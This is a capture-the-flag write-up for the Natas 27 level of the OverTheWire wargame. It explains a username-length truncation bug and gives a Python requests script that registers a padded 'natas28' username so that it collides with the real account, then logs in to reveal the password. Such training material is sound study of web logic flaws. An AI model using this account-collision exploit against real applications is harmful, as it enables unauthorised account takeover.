# Natas 27 → Level 28

## Level Task
Find the Natas 28 password. The source code mentions the level's database wipes itself every 5 minutes.

## My Understanding
Submitting `natas28` as a username along with a password produces a "go away hacker" message, suggesting the server checks whether the username already exists and whether it matches an expected length (64 characters). If we register a *new* user with a 65-character username that starts with `natas28` followed by padding and an extra character, and the server's registration logic truncates/trims usernames to 64 characters on storage, then the *stored* username becomes exactly `natas28` plus 57 spaces (64 bytes total) — with no trailing extra character. Logging in afterward using that exact 64-byte padded string (without the 65th character) should then match the trimmed stored value and succeed, creating/logging into an account that reveals the password.

## Solution
```python
import requests

base = "http://natas27.natas.labs.overthewire.org/"
auth = ("natas27", "[CURRENT-LEVEL_PASSWORD]")

padded_username = "natas28" + " " * 57          # 64 bytes — exact stored form, NO trailing X
create_username = padded_username + "X"          # 65 bytes — passes trim() check at creation
password = "mychosenpass123"

r1 = requests.post(base, auth=auth, data={"username": create_username, "password": password})
print("=== CREATE ===")
print(r1.text)

r2 = requests.post(base, auth=auth, data={"username": padded_username, "password": password})
print("=== LOGIN + DUMP ===")
print(r2.text)
```

## Command Breakdown
- `base`, `auth` — the target URL and current-level credentials.
- `padded_username = "natas28" + " " * 57` — builds the exact 64-byte string we expect to end up stored server-side after truncation (the genuine `natas28` username plus spaces to pad it out to 64 bytes).
- `create_username = padded_username + "X"` — adds one extra character to make a 65-byte username for the *registration* step, deliberately exceeding the length the server trims to.
- `password = "mychosenpass123"` — an arbitrary password we choose for this newly created account.
- `r1 = requests.post(base, auth=auth, data={"username": create_username, "password": password})` — sends the registration request with the oversized (65-byte) username, expecting the server to silently trim it down to 64 bytes on storage.
- `print(...)` — displays the server's response to the creation request.
- `r2 = requests.post(base, auth=auth, data={"username": padded_username, "password": password})` — attempts to log in using the exact 64-byte padded username (matching what should now be stored after trimming), with the same password.
- `print(...)` — displays the login response, which contains the password when the trimmed username matches successfully.

## Key Takeaways
- Off-by-one or boundary-length truncation bugs (e.g., trimming to exactly 64 characters) can be abused to create account collisions that bypass intended uniqueness checks.
- Carefully understanding *exactly* how input is transformed/stored (not just validated) is key to crafting an exploit for logic like this.